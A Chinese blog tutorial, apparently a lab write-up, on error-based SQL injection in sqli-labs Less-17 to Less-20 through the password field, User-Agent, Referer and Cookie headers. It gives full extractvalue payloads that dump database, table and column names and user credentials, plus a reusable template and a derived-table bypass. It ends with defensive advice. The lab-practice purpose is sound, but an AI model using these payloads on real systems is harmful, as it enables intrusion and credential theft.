---
title: 注入点不一定在输入框：密码框、UA、Referer、Cookie 四个隐藏注入点实战（sqli-labs Less17–20）
date: 2026-12-28 23:40:00
categories:
  - 技术
  - 网络安全
tags:
  - SQL注入
  - 报错注入
  - extractvalue
  - UA注入
  - Referer注入
  - Cookie注入
  - sqli-labs
  - Web安全
abbrlink: sqli-hidden-injection-points-less17-20
cover: /images/sqli-less17-20/image-20261228190724330.png
top_img: /images/sqli-less17-20/image-20261228190724330.png
---

> 免责声明：本文仅用于本地授权靶场的网络安全学习与练习，严禁对任何未授权的网站、系统进行渗透测试，请遵守《网络安全法》。

很多人练 SQL 注入，眼睛只盯着 URL 里的 `id` 和登录框的用户名。但真实业务里，**只要某个数据最终被拼进了 SQL 语句，它就可能是注入点**——哪怕它藏在修改密码的新密码里，藏在浏览器自动携带的 User-Agent、Referer、Cookie 里。

这篇用本地授权靶场 sqli-labs 的 Less-17 到 Less-20，把这四类「不在常规查询参数上」的报错注入一次性打通。全程只在自己本地靶场进行，不涉及任何真实系统。

## 一、为什么请求头和密码字段也能注入

后端为了做审计、统计或登录态保持，常常会把这些数据写库或拿去查询：

| 数据来源 | PHP 里常见变量 | 典型用途 |
| --- | --- | --- |
| User-Agent | `HTTP_USER_AGENT` | 记录访客浏览器、终端信息 |
| Referer | `HTTP_REFERER` | 记录来源页、渠道 |
| Cookie | `$_COOKIE` | 识别登录用户、Session 跟踪 |
| 修改密码表单 | `$_POST['passwd']` | `UPDATE users SET password=...` |

对应到这四关，后端操作类型并不一样：

| 关卡 | 注入位置 | 后端大致 SQL | 前置条件 |
| --- | --- | --- | --- |
| Less-17 | POST 的 `passwd` | `UPDATE users SET password=... WHERE username=...` | 知道一个存在的用户名，`uname` 有过滤 |
| Less-18 | `User-Agent` 请求头 | 登录成功后 `INSERT INTO uagents ...` | 先登录，注入在登录请求的 UA 上 |
| Less-19 | `Referer` 请求头 | 登录成功后 `INSERT INTO referers ...` | 先登录，注入在登录请求的 Referer 上 |
| Less-20 | Cookie 里的 `uname` | `SELECT ... FROM users WHERE username=... LIMIT 0,1` | 登录后携带 Cookie 的请求 |

注意 Less-18/19 是 **INSERT 型**、Less-17 是 **UPDATE 型**，它们和普通 SELECT 注入在「怎么收尾」上有个关键区别，下面先讲。

## 二、两个贯穿四关的关键细节

### 1. extractvalue 报错：前缀一定要用 `~`

页面能回显数据库报错时，可以用 `extractvalue()` 让查询结果跟着报错信息吐出来：

```sql
extractvalue(1, concat('~', database()))
```

`extractvalue` 的第二个参数要求是合法的 XPath 表达式。`~`（十六进制 `0x7e`）是一个非法的 XPath 起始字符，MySQL 解析时会抛 `XPATH syntax error`，并把 `~` 后面拼接的内容带进报错：

```text
XPATH syntax error: '~security'
```

这里前缀必须是 `~` 这种非法字符；如果换成 `-` 这类在 XPath 里合法的字符，可能根本不触发报错，也就带不出数据。

另外报错回显有长度限制，拼接结果超过约 32 个字符会被截断。数据长的时候用 `substr()` 按 31 个字符一段翻页取：

```sql
substr((select group_concat(table_name) from information_schema.tables where table_schema=database()), 1, 31)
```

下一段把起始位置改成 `32`、`63`……依次往后挪即可。

### 2. DML / 请求头注入，用 `or '` 配平，而不是 `-- -` 注释

在 `id` 这种 SELECT 数字型注入里，我们习惯用 `-- -` 把后面的语句注释掉。但在 Less-17/18/19 这类 **UPDATE、INSERT** 场景，以及被引号包裹的请求头/Cookie 里，注释掉尾部往往会破坏整条语句的结构（INSERT 后面还有括号和值列表，UPDATE 注释掉 WHERE 还可能波及全表）。

更稳的做法是**退出引号后用 `or` 连接报错函数，结尾再用一个 `'` 和模板自带的闭引号配平**：

```sql
' or extractvalue(1, concat('~', ...)) or '
```

拼进后端的 `'$变量'` 后，首尾两个引号会和原模板配成空字符串，整条语句语法仍然成立。这也是下面四关统一的收尾方式。

### 3. 信息收集四步走

不管注入点在哪，报错注入的信息收集顺序都是固定的：

1. **库名**：`database()`
2. **表名**：查 `information_schema.tables`
3. **字段名**：查 `information_schema.columns`
4. **数据**：`group_concat(concat_ws('-', id, username, password))`

`group_concat` 负责把多行合并成一行，`concat_ws('-', ...)` 负责把同一行的多个字段用分隔符拼起来。

---

## 三、Less-17：注入点在「新密码」而不是用户名

Less-17 的源码里对 `uname` 做了检查和转义，用户名这条路走不通；但 `passwd` 直接进了 UPDATE 语句。所以注入点是修改密码请求里的 `passwd` 参数。

![Less-17 源码中 uname 被检查、passwd 进入 UPDATE](/images/sqli-less17-20/image-20261228190724330.png)

先用一个存在的用户名（本地靶场默认的 `admin` 即可），在密码位置打库名。POST 请求体：

```text
uname=admin&passwd=' or extractvalue(1,concat('~',database())) or '&submit=Submit
```

报错里带出当前库 `security`：

![Less-17 报错取库名 security](/images/sqli-less17-20/image-20261228190831581.png)

接着查表名：

```text
uname=admin&passwd=' or extractvalue(1,concat('~',(select group_concat(table_name) from information_schema.tables where table_schema=database()))) or '&submit=Submit
```

得到 `emails,referers,uagents,users`：

![Less-17 取表名](/images/sqli-less17-20/image-20261228192127143.png)

查 `users` 表的字段：

```text
uname=admin&passwd=' or extractvalue(1,concat('~',(select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'))) or '&submit=Submit
```

得到 `id,username,password`：

![Less-17 取字段名](/images/sqli-less17-20/image-20261228192226096.png)

最后取数据时会踩一个 UPDATE 场景特有的坑：**不能在更新 `users` 表的同时，在子查询里直接 `select ... from users`**，MySQL 会报「不能在 FROM 子句里指定要更新的目标表」。套一层派生表并起别名，把它物化成临时结果集即可绕过：

```text
uname=admin&passwd=' or extractvalue(1,concat('~',(select group_concat(concat_ws('-',id,username,password)) from (select * from users) as tmp))) or '&submit=Submit
```

![Less-17 派生表包装后提取账号字段](/images/sqli-less17-20/image-20261228193333571.png)

关键点就是 `from (select * from users) as tmp` 这层派生表，别名 `tmp` 不能省。

---

## 四、Less-18：User-Agent 请求头注入

Less-18 需要先用任意有效账号登录。登录成功后页面会回显你的 User-Agent，而后端在登录过程中把 UA 写进了 `uagents` 表（INSERT 型）。用 Burp 抓住登录请求，改 `User-Agent` 头即可。

先判型。把 UA 改成一个单引号：

```http
User-Agent: 1'
```

页面报 SQL 语法错误：

![Less-18 User-Agent 单引号报错](/images/sqli-less17-20/image-20261228211000953.png)

再改成两个单引号 `1''`，相当于转义后的合法字符串，页面恢复正常。由此判断是**单引号字符型**。

随后在 UA 上依次跑信息收集四步。取库名：

```http
User-Agent: ' or extractvalue(1,concat('~',database())) or '
```

![Less-18 UA 取库名](/images/sqli-less17-20/image-20261228211141836.png)

取表名：

```http
User-Agent: ' or extractvalue(1,concat('~',(select group_concat(table_name) from information_schema.tables where table_schema=database()))) or '
```

![Less-18 UA 取表名](/images/sqli-less17-20/image-20261228211312739.png)

取字段名：

```http
User-Agent: ' or extractvalue(1,concat('~',(select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'))) or '
```

![Less-18 UA 取字段名](/images/sqli-less17-20/image-20261228211520395.png)

取数据。Less-18 是 INSERT 注入、不存在 Less-17 那种「更新同表」限制，可以直接查 `users`：

```http
User-Agent: ' or extractvalue(1,concat('~',(select group_concat(concat_ws('-',id,username,password)) from users))) or '
```

![Less-18 UA 读取表内数据](/images/sqli-less17-20/image-20261228211554594.png)

---

## 五、Less-19：Referer 请求头注入

Less-19 的套路和 Less-18 几乎一致，只是注入点从 UA 换成了 `Referer`，后端把来源页写进了 `referers` 表。同样先登录，再在登录请求（或登录后携带 Referer 的请求）里改 `Referer` 头。

判型：`Referer: 1'` 报错、`Referer: 1''` 正常，确认为单引号字符型。

![Less-19 Referer 单引号报错](/images/sqli-less17-20/image-20261228211954276.png)

取库名：

```http
Referer: ' or extractvalue(1,concat('~',database())) or '
```

![Less-19 Referer 取库名](/images/sqli-less17-20/image-20261228212026340.png)

取表名：

```http
Referer: ' or extractvalue(1,concat('~',(select group_concat(table_name) from information_schema.tables where table_schema=database()))) or '
```

![Less-19 Referer 取表名](/images/sqli-less17-20/image-20261228212114500.png)

取字段名：

```http
Referer: ' or extractvalue(1,concat('~',(select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'))) or '
```

![Less-19 Referer 取字段名](/images/sqli-less17-20/image-20261228212227700.png)

取数据：

```http
Referer: ' or extractvalue(1,concat('~',(select group_concat(concat_ws('-',id,username,password)) from users))) or '
```

![Less-19 Referer 读取表内数据](/images/sqli-less17-20/image-20261228212302422.png)

---

## 六、Less-20：Cookie 里的 uname 注入

Less-20 登录成功后，后端会把用户名写进 Cookie 的 `uname` 字段；后续请求带着这个 Cookie，后端直接拿它去 `SELECT ... WHERE username='$uname'`。所以注入点是 Cookie。

登录后正常请求里 Cookie 形如：

```http
Cookie: uname=admin
```

判型时改成 `uname=1'`，页面报出带 `LIMIT 0,1` 的语法错误；`uname=1''` 恢复正常，仍是单引号字符型。

![Less-20 Cookie 单引号报错](/images/sqli-less17-20/image-20261228213201607.png)

取库名：

```http
Cookie: uname=' or extractvalue(1,concat('~',database())) or '
```

![Less-20 Cookie 取库名](/images/sqli-less17-20/image-20261228213242869.png)

取表名：

```http
Cookie: uname=' or extractvalue(1,concat('~',(select group_concat(table_name) from information_schema.tables where table_schema=database()))) or '
```

![Less-20 Cookie 取表名](/images/sqli-less17-20/image-20261228213319155.png)

取字段名：

```http
Cookie: uname=' or extractvalue(1,concat('~',(select group_concat(column_name) from information_schema.columns where table_schema=database() and table_name='users'))) or '
```

![Less-20 Cookie 取字段名](/images/sqli-less17-20/image-20261228213355694.png)

取数据：

```http
Cookie: uname=' or extractvalue(1,concat('~',(select group_concat(concat_ws('-',id,username,password)) from users))) or '
```

![Less-20 Cookie 读取表内数据](/images/sqli-less17-20/image-20261228213420480.png)

Less-20 是 SELECT 查询，理论上也可以用 `-- -` 注释掉后面的 `LIMIT`，但为了和前三关保持同一套配平模板、减少出错，这里统一用 `or '` 收尾。

---

## 七、四关对比与通用模板

四关走完会发现，**变的只是注入参数的位置，不变的是判型和信息收集逻辑**：

1. 找到会进 SQL 的输入：密码字段、UA、Referer、Cookie；
2. 用 `1'` / `1''` 做真假对照，确认闭合方式（这四关都是单引号字符型）；
3. 用 `' or extractvalue(...) or '` 配平，按「库 → 表 → 字段 → 数据」推进；
4. 遇到 UPDATE 同表子查询限制，套派生表 `(select ...) as tmp`；
5. 结果被截断就上 `substr()` 分段。

把占位符 `{表达式}` 换掉即可复用：

```sql
' or extractvalue(1,concat('~',({表达式}))) or '
```

## 八、防御：别让请求头成为法外之地

能打出这些洞，根源还是字符串拼接 SQL。对应的修复优先级很明确：

1. **参数化查询 / 预编译是根本**。用 PDO prepared statement、MyBatis 的 `#{}` 等机制，把用户可控数据和 SQL 结构彻底分开；UA、Referer、Cookie 也不例外，不能因为它们是「头」就直接拼接。
2. **服务端校验与最小信任**。请求头同样可被任意伪造，对长度、字符集、Cookie 签名做校验；会话标识尽量用服务端 Session，而不是把用户名明文放进 Cookie。
3. **生产环境关闭详细报错回显**。关掉 `display_errors`，对外返回统一错误页，报错注入会因为看不到 XPATH 信息而失去最直接的回显通道。
4. **数据库账号最小权限**。业务账号不使用 root，按需收回 `FILE`、管理类权限，降低被注入后的横向危害。
5. **WAF 和过滤只是辅助**。关键字过滤可以被编码、函数拆分、大小写和特殊语法绕过，不能替代参数化。

最后再强调一次：以上操作只适用于 sqli-labs 这类本地授权靶场和自己拥有的系统。对未授权的真实站点进行注入测试是违法行为，技术练习请留在合法环境里。

如果对 Burp 抓包和 DVWA 靶场搭建还不熟，可以先看前面两篇：[Windows 搭建 DVWA 靶场完整教程](https://www.webarserker.com/2026/12/03/dvwa-setup-tutorial/) 和 [Burp Intruder 爆破 DVWA 登录](https://www.webarserker.com/2026/12/04/burp-intruder-dvwa-brute-force/)。
